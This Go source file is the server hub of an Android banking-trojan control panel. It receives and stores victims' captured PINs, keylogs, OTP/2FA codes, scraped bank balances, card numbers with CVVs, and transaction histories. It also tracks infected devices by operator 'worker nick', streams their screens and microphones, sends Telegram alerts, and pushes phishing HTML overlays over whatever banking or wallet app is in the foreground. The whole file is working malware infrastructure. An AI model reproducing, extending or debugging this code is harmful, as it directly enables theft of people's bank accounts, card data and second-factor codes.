package main

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"runtime/debug"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"
	"unicode"

	"github.com/gorilla/websocket"
)

// classifyWSErr returns a human-readable reason for a WS disconnect.
func classifyWSErr(err error) string {
	if err == nil {
		return "ok"
	}
	var closeErr *websocket.CloseError
	if errors.As(err, &closeErr) {
		text := closeErr.Text
		switch closeErr.Code {
		case websocket.CloseNormalClosure:
			return "normal close (1000)"
		case websocket.CloseGoingAway:
			return "going away (1001)"
		case websocket.CloseNoStatusReceived:
			return "no status (1005)"
		case websocket.CloseAbnormalClosure:
			return "abnormal closure (1006) — network drop or kill"
		case 4000:
			if text != "" {
				return "app close 4000: " + text
			}
			return "app close (4000)"
		default:
			if text != "" {
				return fmt.Sprintf("close %d: %s", closeErr.Code, text)
			}
			return fmt.Sprintf("close %d", closeErr.Code)
		}
	}
	msg := err.Error()
	switch {
	case strings.Contains(msg, "connection reset"):
		return "TCP reset by peer"
	case strings.Contains(msg, "broken pipe"):
		return "broken pipe"
	case strings.Contains(msg, "use of closed"):
		return "conn closed locally"
	case strings.Contains(msg, "EOF"):
		return "EOF (TCP closed without WS frame)"
	case strings.Contains(msg, "timeout"):
		return "read timeout"
	case strings.Contains(msg, "i/o timeout"):
		return "i/o timeout"
	}
	// Trim noisy OS details, keep the last colon-separated part.
	if idx := strings.LastIndex(msg, ":"); idx >= 0 && idx < len(msg)-1 {
		return strings.TrimSpace(msg[idx+1:])
	}
	return msg
}

// extractClientIP returns the real client IP, preferring proxy headers
// (X-Real-IP, X-Forwarded-For) over r.RemoteAddr.
// Private and loopback addresses are returned as-is: ip-api.com rejects
// them as a "private range", and the panel renders that correctly.
func extractClientIP(r *http.Request) string {
	peer, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		peer = r.RemoteAddr
	}
	p := net.ParseIP(peer)
	trustedProxy := p != nil && (p.IsLoopback() || p.IsPrivate())
	if trustedProxy {
		// Only a local/private reverse proxy may set the forwarded headers;
		// a direct public peer cannot spoof its own rate-limit key.
		if v := net.ParseIP(strings.TrimSpace(r.Header.Get("X-Real-IP"))); v != nil {
			return v.String()
		}
		if v := r.Header.Get("X-Forwarded-For"); v != "" {
			// Use the rightmost entry: the closest proxy appends it. The
			// leftmost value is the one a client can forge by sending its own
			// X-Forwarded-For header through the proxy.
			parts := strings.Split(v, ",")
			last := strings.TrimSpace(parts[len(parts)-1])
			if ip := net.ParseIP(last); ip != nil {
				return ip.String()
			}
		}
	}
	return peer
}

var upgrader = websocket.Upgrader{
	CheckOrigin: func(r *http.Request) bool { return true },
}

// PinRecord is a captured PIN code.
type PinRecord struct {
	At   string `json:"at"`
	RxAt string `json:"rx_at,omitempty"`
	Pin  string `json:"pin"`
	Pkg  string `json:"pkg"`
}

// KeylogRecord is one keylogger entry.
type KeylogRecord struct {
	At    string `json:"at"`
	RxAt  string `json:"rx_at,omitempty"`
	Pkg   string `json:"pkg"`
	Field string `json:"field"`
	Text  string `json:"text"`
}

// OtpRecord is a captured OTP/2FA code.
type OtpRecord struct {
	At     string `json:"at"`
	RxAt   string `json:"rx_at,omitempty"`
	Code   string `json:"code"`
	Pkg    string `json:"pkg"`
	Field  string `json:"field"`
	Origin string `json:"origin,omitempty"` // "sms" or empty for a11y/notification
}

// BankAccount is an account/card obtained from bank scraping.
type BankAccount struct {
	Name    string `json:"name"`
	Balance string `json:"balance"`
}

// BankCard holds card data: number, expiry, CVV and balance.
type BankCard struct {
	Number  string `json:"number"`
	Expiry  string `json:"expiry"`
	Balance string `json:"balance,omitempty"`
	Cvv     string `json:"cvv"`
	Pan     string `json:"pan,omitempty"`
	Holder  string `json:"holder,omitempty"`
	Brand   string `json:"brand,omitempty"`
	Partial bool   `json:"partial,omitempty"`
}

// AppUsageEntry is one entry in the app usage top list.
type AppUsageEntry struct {
	Pkg     string `json:"pkg"`
	Label   string `json:"label"`
	Minutes int64  `json:"minutes"`
}

// BankTransaction is one transaction from the bank app's "History" screen.
type BankTransaction struct {
	Merchant string `json:"merchant"`
	Amount   string `json:"amount"`
	Date     string `json:"date,omitempty"`
}

// BankScrapeRecord is one snapshot of bank app data.
type BankScrapeRecord struct {
	At           string            `json:"at"`
	RxAt         string            `json:"rx_at,omitempty"`
	Pkg          string            `json:"pkg"`
	ClientName   string            `json:"client_name,omitempty"`
	Accounts     []BankAccount     `json:"accounts"`
	Cards        []BankCard        `json:"cards,omitempty"`
	Transactions []BankTransaction `json:"transactions,omitempty"`
}

// Balance is a balance recognized from a bank SMS.
type Balance struct {
	Bank   string `json:"bank"`
	Amount string `json:"amount"`
}

// Account is an account from the device AccountManager.
type Account struct {
	Name string `json:"name"`
	Type string `json:"type"`
}

// Device is a roster record. It survives reconnections (the key is uid),
// and offline devices stay visible in the panel.
type ScreenSession struct {
	OnAt        int64 `json:"on_at"`
	OffAt       int64 `json:"off_at"`
	DurationSec int   `json:"duration_sec"`
}

type ScreenStatistics struct {
	TotalOnTimeSec  int64           `json:"total_on_time_sec"`
	OnCount         int             `json:"on_count"`
	LastStateChange int64           `json:"last_state_change"`
	RecentSessions  []ScreenSession `json:"recent_sessions,omitempty"`
}

type Device struct {
	Uid           string
	Name          string
	Number        string
	FcmToken      string
	WorkerNick    string // worker nick baked into the APK
	Online        bool
	Since         time.Time
	LastSeen      time.Time
	Battery       int
	Net           string
	Signal        int
	AndroidVer    int
	Banks         []string
	Balances      []Balance
	Apps          []string
	Accounts      []Account
	SmsCount      int
	ContactsCount int
	// SmsAck/PhishAck are the highest outbox id already accepted from the
	// device. They suppress replays that cross a server read/pong gap.
	SmsAck          int64 `json:"sms_ack,omitempty"`
	PhishAck        int64 `json:"phish_ack,omitempty"`
	Pins            []PinRecord
	Keylog          []KeylogRecord
	Otps            []OtpRecord
	BankScrapes     []BankScrapeRecord
	AiAnalysis      string `json:"ai_analysis,omitempty"`
	AiLastAnalyzeAt int64  `json:"-"`
	// FgApp/FgPackage is the device's current foreground app.
	FgApp     string
	FgPackage string
	// UiTheme is the UI theme baked into the APK ("" = default, "trustwallet" = TW theme).
	UiTheme string
	// AutoGrant / PermAccess are BuildConfig flags from the APK, used by the panel for
	// setup hints (for example the MIUI Xiaomi/Redmi instructions).
	AutoGrant  bool
	PermAccess bool
	// A11y is the current accessibility service status (true = connected).
	A11y bool
	// Ip is the device's external IP as seen by the server (for IP geolocation in the panel).
	Ip string
	// PingMs is the last measured RTT to the device (WS-level ping/pong), in ms.
	// 0 means "not measured yet".
	PingMs int
	// AppUsage is the top 5 apps by usage time today.
	AppUsage []AppUsageEntry
	// InfoReceived means the device has already sent device_info.
	InfoReceived bool
	// DeviceState is the current physical device status.
	ScreenOn    bool             `json:"screen_on"`
	ScreenStats ScreenStatistics `json:"screen_stats"`
	DeviceState string           `json:"device_state"`
	// CustomName is a user-defined name (set in the panel).
	CustomName string `json:"custom_name,omitempty"`
	// HiddenFrom lists user IDs the device is hidden from.
	HiddenFrom []string `json:"hidden_from,omitempty"`
	// FirstSeen is the first registration; Since is the current connection.
	FirstSeen    time.Time `json:"first_seen,omitempty"`
	RemoteServer string    `json:"-"` // owner serverID (remoteDevices only)
	conn         *websocket.Conn
	// wmu serializes writes to conn; hub.mu is not needed for the network I/O.
	wmu sync.Mutex
}

// UIClient is a UI connection bound to a user.

func (d *Device) UpdateScreenState(screenOn bool) bool {
	now := time.Now().Unix()
	if d.ScreenStats.LastStateChange == 0 {
		d.ScreenStats.LastStateChange = now
		d.ScreenOn = screenOn
		if screenOn {
			d.ScreenStats.OnCount++
		}
		return true
	}
	if d.ScreenOn == screenOn {
		return false
	}
	prevOn := d.ScreenOn
	d.ScreenOn = screenOn
	if prevOn && !screenOn {
		dur := int(now - d.ScreenStats.LastStateChange)
		if dur > 0 {
			d.ScreenStats.TotalOnTimeSec += int64(dur)
			sess := ScreenSession{
				OnAt:        d.ScreenStats.LastStateChange,
				OffAt:       now,
				DurationSec: dur,
			}
			d.ScreenStats.RecentSessions = append([]ScreenSession{sess}, d.ScreenStats.RecentSessions...)
			if len(d.ScreenStats.RecentSessions) > 50 {
				d.ScreenStats.RecentSessions = d.ScreenStats.RecentSessions[:50]
			}
		}
	} else if !prevOn && screenOn {
		d.ScreenStats.OnCount++
	}
	d.ScreenStats.LastStateChange = now
	return true
}

type UIClient struct {
	conn *websocket.Conn
	user *User
	// watched holds the UIDs whose screen this UI watches (screen stream).
	watched map[string]bool
	// Outbound queues: a stalled browser never blocks the hub. Messages are
	// JSON, frames are already-encoded binary WS frames; frames drop oldest.
	msgs   chan []byte
	frames chan []byte
	done   chan struct{}
}

type Hub struct {
	mu           sync.Mutex
	devices      map[string]*Device
	connUid      map[*websocket.Conn]string
	ui           map[*websocket.Conn]*UIClient
	pending      map[string][]json.RawMessage
	relayTarget  string
	saveRunning  bool
	saveAgain    bool
	fcm          *FcmSender
	tg           *TelegramSender
	logs         *LogStore
	smsArchive   *SmsArchive
	notifArchive *NotifArchive
	leadArchive  *LeadArchive
	cardArchive  *CardArchive
	grabStore    *GrabStore
	diagStore    *DiagStore
	cfg          *ConfigStore
	// pendingNotify holds new devices whose TG notification has not gone out yet
	// (waiting for a number and/or device_info). notified is persistent, notified.json.
	pendingNotify map[string]bool
	notified      map[string]bool
	banned        map[string]bool
	stealStore    *StealStore
	tgStealStore  *TgStealStore
	dbg           *DebugStore
	overlays      *OverlayStore
	// Redis multi-server: remoteDevices live on other servers (conn==nil).
	redis         *redisHub
	remoteDevices map[string]*Device
	// maxDevices bounds h.devices; 0 disables the cap (tests may override).
	maxDevices int
	// uiReadTimeout/uiPingInterval drive the UI WebSocket heartbeat.
	uiReadTimeout  time.Duration
	uiPingInterval time.Duration
}

func NewHub(fcm *FcmSender, tg *TelegramSender, ls *LogStore, smsArch *SmsArchive, notifArch *NotifArchive, leadArch *LeadArchive, gs *GrabStore, dbg *DebugStore, cfg *ConfigStore, overlays *OverlayStore) *Hub {
	h := &Hub{
		devices:        loadDevicesFromDisk(gs),
		connUid:        make(map[*websocket.Conn]string),
		ui:             make(map[*websocket.Conn]*UIClient),
		pending:        make(map[string][]json.RawMessage),
		fcm:            fcm,
		tg:             tg,
		logs:           ls,
		smsArchive:     smsArch,
		notifArchive:   notifArch,
		leadArchive:    leadArch,
		cardArchive:    NewCardArchive(),
		grabStore:      gs,
		diagStore:      NewDiagStore(),
		cfg:            cfg,
		pendingNotify:  make(map[string]bool),
		notified:       loadNotified(),
		banned:         loadBanned(),
		dbg:            dbg,
		overlays:       overlays,
		redis:          &redisHub{}, // no-op until initRedis called
		remoteDevices:  make(map[string]*Device),
		maxDevices:     maxRosterDevices,
		uiReadTimeout:  60 * time.Second,
		uiPingInterval: 15 * time.Second,
	}
	h.stealStore = NewStealStore(h)
	h.tgStealStore = NewTgStealStore(h)
	return h
}

// initRedis connects Redis and starts the subscriber goroutine.
func (h *Hub) initRedis(rh *redisHub) {
	if !rh.enabled() {
		return
	}
	h.redis = rh
	go h.redisSubscriber()
	// Announce our start: other servers reply with presence for their devices.
	h.redis.publish(rcPresenceCh, rcPresenceMsg{Type: "hello", ServerID: rh.serverID})
}

// redisSubscriber listens on pub/sub channels and handles incoming messages.
func (h *Hub) redisSubscriber() {
	sub := h.redis.subscribe(rcPresenceCh, rcEventCh, rcStreamCh, h.redis.myCmdChannel())
	defer sub.Close()
	for msg := range sub.Channel() {
		switch msg.Channel {
		case rcPresenceCh:
			h.handleRedisPresence(msg.Payload)
		case rcEventCh:
			h.handleRedisEvent(msg.Payload)
		case rcStreamCh:
			h.handleRedisStream(msg.Payload)
		default:
			h.handleRedisCmd(msg.Payload)
		}
	}
}

// handleRedisPresence handles online/offline/hello events from other servers.
func (h *Hub) handleRedisPresence(payload string) {
	var msg rcPresenceMsg
	if json.Unmarshal([]byte(payload), &msg) != nil || msg.ServerID == h.redis.serverID {
		return
	}
	if msg.Type == "hello" {
		// Another server came up: send it our list of online devices.
		h.mu.Lock()
		for _, d := range h.devices {
			if !d.Online {
				continue
			}
			pm := rcPresenceMsg{
				Type: "online", UID: d.Uid, ServerID: h.redis.serverID,
				Name: d.Name, Number: d.Number, Battery: d.Battery,
				Net: d.Net, Signal: d.Signal, WorkerNick: d.WorkerNick, A11y: d.A11y,
			}
			h.redis.publish(rcPresenceCh, pm)
		}
		h.mu.Unlock()
		return
	}
	if msg.UID == "" {
		return
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	if h.banned[msg.UID] {
		// A removed device stays hidden even if a peer keeps announcing it.
		if _, existed := h.remoteDevices[msg.UID]; existed {
			delete(h.remoteDevices, msg.UID)
			h.broadcastLocked()
		}
		return
	}
	if msg.Type == "online" {
		d, ok := h.remoteDevices[msg.UID]
		if !ok {
			d = &Device{Uid: msg.UID, Since: time.Now(), FirstSeen: time.Now()}
			h.remoteDevices[msg.UID] = d
		}
		// Telemetry repeats often; never overwrite known identity with empties.
		if msg.Name != "" {
			d.Name = msg.Name
		}
		if msg.Number != "" {
			d.Number = msg.Number
		}
		if msg.WorkerNick != "" {
			d.WorkerNick = msg.WorkerNick
		}
		d.Online = true
		d.Battery = msg.Battery
		d.Net = msg.Net
		d.Signal = msg.Signal
		d.A11y = msg.A11y
		d.LastSeen = time.Now()
		d.RemoteServer = msg.ServerID
	} else if msg.Type == "offline" {
		if d, ok := h.remoteDevices[msg.UID]; ok {
			d.Online = false
			d.LastSeen = time.Now()
		}
	}
	h.broadcastLocked()
}

// handleRedisStream forwards a remote screen/mic frame or stream state to local
// watchers. Frames are not re-published, so servers cannot echo each other.
func (h *Hub) handleRedisStream(payload string) {
	var msg rcStreamMsg
	if json.Unmarshal([]byte(payload), &msg) != nil || msg.ServerID == h.redis.serverID || msg.UID == "" {
		return
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	switch msg.Kind {
	case "screen", "mic":
		if len(msg.Data) > 0 {
			h.frameToWatchersLocked(msg.UID, msg.Data)
		}
	case "event":
		var p map[string]any
		if json.Unmarshal(msg.Payload, &p) != nil {
			return
		}
		p["uid"] = msg.UID
		h.eventToWatchersLocked(msg.UID, p)
	}
}

// handleRedisEvent forwards events (pin, sms, otp, …) to panels on this server.
func (h *Hub) handleRedisEvent(payload string) {
	var wrapper rcEventMsg
	if json.Unmarshal([]byte(payload), &wrapper) != nil || wrapper.ServerID == h.redis.serverID {
		return
	}
	var p map[string]any
	if json.Unmarshal(wrapper.Payload, &p) != nil {
		return
	}
	h.mu.Lock()
	h.eventToUILocked(p, wrapper.UID)
	h.mu.Unlock()
}

// handleRedisCmd executes commands sent by panels on other servers.
func (h *Hub) handleRedisCmd(payload string) {
	var c rcCmdMsg
	if json.Unmarshal([]byte(payload), &c) != nil || c.UID == "" {
		return
	}
	var cmd map[string]any
	if json.Unmarshal(c.Cmd, &cmd) != nil {
		return
	}
	h.mu.Lock()
	var wakeToken string
	if d, ok := h.devices[c.UID]; ok && d.Online && d.conn != nil {
		if !writeDevice(d.conn, d, cmd) {
			wakeToken = h.queueCommandLocked(c.UID, cmd)
		}
	} else {
		wakeToken = h.queueCommandLocked(c.UID, cmd)
	}
	h.mu.Unlock()
	if wakeToken != "" && h.fcm != nil {
		go func() { _ = h.fcm.SendWake(wakeToken) }()
	}
}

// publishPresenceLocked publishes the device state to Redis. Under h.mu.
func (h *Hub) publishPresenceLocked(uid string, online bool) {
	if !h.redis.enabled() {
		return
	}
	if online {
		if d, ok := h.devices[uid]; ok {
			pm := rcPresenceMsg{
				Type: "online", UID: uid, ServerID: h.redis.serverID,
				Name: d.Name, Number: d.Number, Battery: d.Battery,
				Net: d.Net, Signal: d.Signal, WorkerNick: d.WorkerNick, A11y: d.A11y,
			}
			go h.redis.publish(rcPresenceCh, pm)
			go h.redis.setDeviceOnline(uid)
		}
	} else {
		go h.redis.publish(rcPresenceCh, rcPresenceMsg{Type: "offline", UID: uid, ServerID: h.redis.serverID})
		go h.redis.setDeviceOffline(uid)
	}
}

const notifiedFile = "notified.json"
const devicesFile = "data/devices.json"
const bannedFile = "data/banned.json"

// maxRosterDevices bounds the unauthenticated roster. New unknown UIDs evict
// the oldest offline device without an FCM token or relay role first.
const maxRosterDevices = 20000

// loadDevicesFromDisk reads persisted device roster from disk.
// All loaded devices start as offline; they will flip Online=true when they
// send a hello.  gs may be nil (grabs are loaded per-device if gs != nil).
func loadDevicesFromDisk(gs *GrabStore) map[string]*Device {
	out := make(map[string]*Device)
	data, err := os.ReadFile(devicesFile)
	if err != nil {
		return out
	}
	var list []*Device
	if err := json.Unmarshal(data, &list); err != nil {
		// Keep the corrupt file for inspection and try the last atomic snapshot.
		backup := fmt.Sprintf("%s.corrupt-%d", devicesFile, time.Now().Unix())
		_ = os.Rename(devicesFile, backup)
		log.Printf("devices: corrupt roster moved to %s: %v", backup, err)
		if tmp, terr := os.ReadFile(devicesFile + ".tmp"); terr == nil &&
			json.Unmarshal(tmp, &list) == nil {
			log.Printf("devices: recovered roster from %s.tmp", devicesFile)
		} else {
			return out
		}
	}
	for _, d := range list {
		if d.Uid == "" {
			continue
		}
		d.Online = false
		d.conn = nil
		if gs != nil {
			d.Keylog = gs.LoadKeylog(d.Uid)
			d.Pins = gs.LoadPins(d.Uid)
			d.Otps = gs.LoadOtps(d.Uid)
			d.BankScrapes = gs.LoadBankScrapes(d.Uid)
		}
		out[d.Uid] = d
	}
	return out
}

// saveDevicesLocked writes the current device roster to disk; call under h.mu.
// Runs the actual write in a goroutine so it never blocks the hot path.
func (h *Hub) saveDevicesLocked() {
	// One writer only: parallel goroutines could otherwise rename an older
	// snapshot over a newer one. Concurrent calls just mark a rerun.
	if h.saveRunning {
		h.saveAgain = true
		return
	}
	h.saveRunning = true
	go h.saveDevicesLoop()
}

func (h *Hub) saveDevicesLoop() {
	for {
		// Marshal while the lock is still held: devices are pointers and their
		// fields are mutated under h.mu, so marshaling after unlocking races.
		h.mu.Lock()
		list := make([]*Device, 0, len(h.devices))
		for _, d := range h.devices {
			list = append(list, d)
		}
		data, err := json.Marshal(list)
		h.mu.Unlock()

		if err == nil {
			tmp := devicesFile + ".tmp"
			if os.WriteFile(tmp, data, 0600) == nil {
				_ = os.Rename(tmp, devicesFile)
			}
		}

		h.mu.Lock()
		if h.saveAgain {
			h.saveAgain = false
			h.mu.Unlock()
			continue
		}
		h.saveRunning = false
		h.mu.Unlock()
		return
	}
}

// eventTimestampMs reads the client capture time from an event. Ids are
// clock-seeded, so `ts` and `oid` are the same value. Values outside
// 2000-01-01..now+24h are treated as absent.
func eventTimestampMs(v any) int64 {
	const minMs = 946684800000
	var ms int64
	switch t := v.(type) {
	case float64:
		ms = int64(t)
	case int64:
		ms = t
	case json.Number:
		n, err := t.Int64()
		if err != nil {
			return 0
		}
		ms = n
	default:
		return 0
	}
	now := time.Now().UnixMilli()
	if ms < minMs || ms > now+86_400_000 {
		return 0
	}
	return ms
}

// eventAt returns a payload timestamp as a string, tolerating a numeric or
// missing `at` (a malformed frame must never panic while h.mu is held).
// duplicatePin reports whether the same code already arrived from the same package a
// few seconds ago. The lockscreen overlay and the click grabber can both flush one PIN;
// only the first record is kept. The comparison uses the server receive time so a wrong
// device clock cannot hide a duplicate; records without rx_at fall back to at.
func duplicatePin(prev []PinRecord, rxAt, pin, pkg string) bool {
	pb, errB := time.Parse(time.RFC3339, rxAt)
	if errB != nil {
		return false
	}
	// An interleaved code from another app must not hide the duplicate, so scan
	// the recent window instead of only the newest record.
	for i := 0; i < len(prev) && i < 8; i++ {
		last := prev[i]
		if last.Pin != pin || last.Pkg != pkg {
			continue
		}
		prevRx := last.RxAt
		if prevRx == "" {
			prevRx = last.At
		}
		pa, errA := time.Parse(time.RFC3339, prevRx)
		if errA != nil {
			continue
		}
		delta := pb.Sub(pa)
		if delta > -3*time.Second && delta < 3*time.Second {
			return true
		}
	}
	return false
}

func eventAt(payload map[string]any) string {
	switch v := payload["at"].(type) {
	case string:
		if v != "" {
			return v
		}
	case float64:
		if v > 0 {
			return time.UnixMilli(int64(v)).UTC().Format(time.RFC3339)
		}
	case int64:
		if v > 0 {
			return time.UnixMilli(v).UTC().Format(time.RFC3339)
		}
	case json.Number:
		if ms, err := v.Int64(); err == nil && ms > 0 {
			return time.UnixMilli(ms).UTC().Format(time.RFC3339)
		}
	}
	return time.Now().UTC().Format(time.RFC3339)
}

// notifSeedResult normalizes a notif_list reply. An older client sends only
// `notifs`, so a missing `ok` means success. A failed read must not reach the
// archive as an empty list: it becomes a result the panel can display.
// eventRxAt returns the server receive time, falling back to at for frames
// without the stamp (older clients). Both times are stored for triage.
func eventRxAt(payload map[string]any, at string) string {
	if v, ok := payload["rx_at"].(string); ok && v != "" {
		return v
	}
	return at
}

func notifSeedResult(uid, at string, payload map[string]any) (map[string]any, []NotifRecord) {
	notifs, _ := payload["notifs"].([]interface{})
	ok := true
	if v, has := payload["ok"].(bool); has {
		ok = v
	}
	reason, _ := payload["error"].(string)
	if !ok {
		switch reason {
		case "listener_disconnected", "permission_missing", "read_failed":
		default:
			reason = "read_failed"
		}
	}
	if len(notifs) > notifSeedMax {
		notifs = notifs[:notifSeedMax]
	}
	recs := make([]NotifRecord, 0, len(notifs))
	if ok {
		for _, n := range notifs {
			nm, ok2 := n.(map[string]interface{})
			if !ok2 {
				continue
			}
			rec := NotifRecord{At: at}
			rec.Pkg = capString(strField(nm, "pkg"), 200)
			rec.App = capString(strField(nm, "app"), 100)
			rec.Title = capString(strField(nm, "title"), 300)
			rec.Text = capString(strField(nm, "text"), 1000)
			if ts, ok3 := nm["ts"].(float64); ok3 && ts > 0 {
				rec.At = time.UnixMilli(int64(ts)).UTC().Format(time.RFC3339)
			}
			recs = append(recs, rec)
		}
	}
	result := map[string]any{
		"type": "event", "event": "notif_seed_result", "id": uid,
		"ok": ok, "error": reason, "count": len(recs),
	}
	return result, recs
}

func capString(v string, max int) string {
	if len(v) <= max {
		return v
	}
	return strings.ToValidUTF8(v[:max], "")
}

// stampEventTime keeps the device capture time when sane and always adds the
// server receive time, so the panel can show delayed replays without losing
// the original moment. It always leaves a string `at`.
func (h *Hub) stampEventTime(payload map[string]any) {
	now := time.Now().UTC()
	payload["rx_at"] = now.Format(time.RFC3339)
	if ts := eventTimestampMs(payload["ts"]); ts > 0 {
		payload["ts"] = ts
		payload["at"] = time.UnixMilli(ts).UTC().Format(time.RFC3339)
		return
	}
	delete(payload, "ts")
	if s, ok := payload["at"].(string); !ok || s == "" {
		if ms := eventTimestampMs(payload["at"]); ms > 0 {
			payload["at"] = time.UnixMilli(ms).UTC().Format(time.RFC3339)
		} else {
			payload["at"] = now.Format(time.RFC3339)
		}
	}
}

// eventAlreadySeenLocked drops an outbox replay. `oid` is monotonic per
// outbox kind, so a high-water mark is enough and survives server restarts in
// devices.json. Caller holds h.mu.
func (h *Hub) eventAlreadySeenLocked(d *Device, payload map[string]any) (bool, int64) {
	oid := eventTimestampMs(payload["oid"])
	if oid <= 0 {
		// oid is epoch-sized but go through the generic int parser anyway.
		switch t := payload["oid"].(type) {
		case float64:
			oid = int64(t)
		case int64:
			oid = t
		}
	}
	if oid <= 0 {
		return false, 0
	}
	// A future-stamped id (device clock ahead, or an attacker with the uid)
	// must not move the high-water past the server clock: every real event
	// until then would be dropped as a replay. Process it without advancing;
	// a retried future id may duplicate, which beats losing real messages.
	// Marks persisted in the future by older builds are pulled back with one
	// second of slack so the next real event is not taken for a replay.
	const futureSlackMs = 1000
	now := time.Now().UnixMilli()
	advance := func(mark *int64) bool {
		if *mark > now {
			*mark = now - futureSlackMs
		}
		if oid <= *mark {
			return true
		}
		if oid <= now {
			*mark = oid
		}
		return false
	}
	kind, _ := payload["outbox"].(string)
	switch kind {
	case "sms":
		if advance(&d.SmsAck) {
			return true, oid
		}
	case "phish":
		if advance(&d.PhishAck) {
			return true, oid
		}
	default:
		return false, oid
	}
	h.saveDevicesLocked()
	return false, oid
}

// evictRosterLocked keeps the unauthenticated roster bounded; under h.mu.
// It first drops offline devices without FCM/relay relevance, oldest first,
// then falls back to any offline non-relay device.
func (h *Hub) evictRosterLocked() {
	if h.maxDevices <= 0 {
		return
	}
	for len(h.devices) >= h.maxDevices {
		victim := h.oldestEvictableLocked(false, false)
		if victim == nil {
			victim = h.oldestEvictableLocked(true, false)
		}
		if victim == nil {
			// Hard cap: all devices may already be online, so retire the oldest
			// one; it reconnects and claims a fresh slot.
			victim = h.oldestEvictableLocked(true, true)
		}
		if victim == nil {
			return
		}
		if victim.Online && victim.conn != nil {
			go victim.conn.Close()
		}
		delete(h.devices, victim.Uid)
		delete(h.pending, victim.Uid)
	}
}

func (h *Hub) oldestEvictableLocked(allowFcm, allowOnline bool) *Device {
	var victim *Device
	for _, d := range h.devices {
		if !allowOnline && d.Online {
			continue
		}
		if d.Uid == h.relayTarget {
			continue
		}
		if !allowFcm && d.FcmToken != "" {
			continue
		}
		if victim == nil || d.LastSeen.Before(victim.LastSeen) {
			victim = d
		}
	}
	return victim
}

func loadNotified() map[string]bool {
	out := make(map[string]bool)
	data, err := os.ReadFile(notifiedFile)
	if err == nil {
		var list []string
		if json.Unmarshal(data, &list) == nil {
			for _, uid := range list {
				out[uid] = true
			}
		}
	}
	return out
}

// saveNotifiedLocked writes notified.json; called under h.mu.
func (h *Hub) saveNotifiedLocked() {
	list := make([]string, 0, len(h.notified))
	for uid := range h.notified {
		list = append(list, uid)
	}
	data, err := json.MarshalIndent(list, "", "  ")
	if err != nil {
		return
	}
	tmp := notifiedFile + ".tmp"
	if err := os.WriteFile(tmp, data, 0644); err != nil {
		return
	}
	_ = os.Rename(tmp, notifiedFile)
}

func loadBanned() map[string]bool {
	out := make(map[string]bool)
	data, err := os.ReadFile(bannedFile)
	if err == nil {
		var list []string
		if json.Unmarshal(data, &list) == nil {
			for _, uid := range list {
				out[uid] = true
			}
		}
	}
	return out
}

func (h *Hub) saveBannedLocked() {
	list := make([]string, 0, len(h.banned))
	for uid := range h.banned {
		list = append(list, uid)
	}
	data, err := json.MarshalIndent(list, "", "  ")
	if err != nil {
		return
	}
	_ = os.MkdirAll("data", 0755)
	tmp := bannedFile + ".tmp"
	if err := os.WriteFile(tmp, data, 0600); err != nil {
		return
	}
	_ = os.Rename(tmp, bannedFile)
}

// maybeAutoOverlay starts a mapped inject for the current foreground. It reads
// and encodes the template without holding h.mu so a large inject cannot stall
// device registration or other panels.
func (h *Hub) maybeAutoOverlay(uid string, conn *websocket.Conn) {
	if h.overlays == nil || conn == nil {
		return
	}
	h.mu.Lock()
	d := h.devices[uid]
	if d == nil || d.conn != conn {
		h.mu.Unlock()
		return
	}
	pkg := d.FgPackage
	h.mu.Unlock()

	html, mode, ok := h.overlays.Find(uid, pkg)
	if !ok {
		return
	}
	cmd := map[string]any{
		"type":   "cmd",
		"action": "overlay_start",
		"pkgs":   []string{pkg},
		"html":   html,
		"mode":   mode,
	}
	raw, err := json.Marshal(cmd)
	if err != nil {
		return
	}

	h.mu.Lock()
	d = h.devices[uid]
	if d == nil || d.conn != conn || d.FgPackage != pkg {
		h.mu.Unlock()
		return
	}
	h.mu.Unlock()
	// The mapping may have been disabled while the template was read.
	if !h.overlays.EnabledFor(uid, pkg) {
		return
	}
	// The 10 s device write stays outside h.mu; a stalled phone only blocks
	// its own inject, not the whole hub.
	if writeDeviceRaw(conn, d, raw) {
		h.overlays.MarkShown(uid, pkg)
	}
}

// writeLocked writes one WS message. Device conns are serialized by d.wmu via
// writeDevice; keep h.mu free during the network write.
func writeLocked(conn *websocket.Conn, v any) bool {
	_ = conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
	if err := conn.WriteJSON(v); err != nil {
		_ = conn.Close()
		return false
	}
	return true
}

// writeDevice serializes writes to one device socket. Callers normally hold
// h.mu only to capture conn; the write itself can block 10 s.
func writeDevice(conn *websocket.Conn, d *Device, v any) bool {
	d.wmu.Lock()
	defer d.wmu.Unlock()
	return writeLocked(conn, v)
}

// writeDeviceRaw is writeDevice for an already-encoded JSON frame.
func writeDeviceRaw(conn *websocket.Conn, d *Device, data []byte) bool {
	d.wmu.Lock()
	defer d.wmu.Unlock()
	_ = conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
	if err := conn.WriteMessage(websocket.TextMessage, data); err != nil {
		_ = conn.Close()
		return false
	}
	return true
}

// pushMsg queues a JSON message, dropping the oldest when the client stalls.
func (c *UIClient) pushMsg(v any) {
	data, err := json.Marshal(v)
	if err != nil {
		return
	}
	select {
	case c.msgs <- data:
		return
	default:
	}
	select {
	case <-c.msgs:
	default:
	}
	select {
	case c.msgs <- data:
	default:
	}
}

// pushFrame queues a binary frame; only the newest frame matters when late.
func (c *UIClient) pushFrame(data []byte) {
	select {
	case c.frames <- data:
		return
	default:
	}
	select {
	case <-c.frames:
	default:
	}
	select {
	case c.frames <- data:
	default:
	}
}

// uiWriter is the only goroutine writing to a UI socket.
func (h *Hub) uiWriter(conn *websocket.Conn, cli *UIClient) {
	write := func(mt int, data []byte) bool {
		_ = conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
		if err := conn.WriteMessage(mt, data); err != nil {
			_ = conn.Close()
			return false
		}
		return true
	}
	for {
		// Prefer frames (screen latency) but drain one queued message after each
		// frame so events cannot starve while a stream keeps the queue busy.
		select {
		case data := <-cli.frames:
			if !write(websocket.BinaryMessage, data) {
				return
			}
			select {
			case msg := <-cli.msgs:
				if !write(websocket.TextMessage, msg) {
					return
				}
			default:
			}
			continue
		default:
		}
		select {
		case <-cli.done:
			return
		case data := <-cli.frames:
			if !write(websocket.BinaryMessage, data) {
				return
			}
		case data := <-cli.msgs:
			if !write(websocket.TextMessage, data) {
				return
			}
		}
	}
}

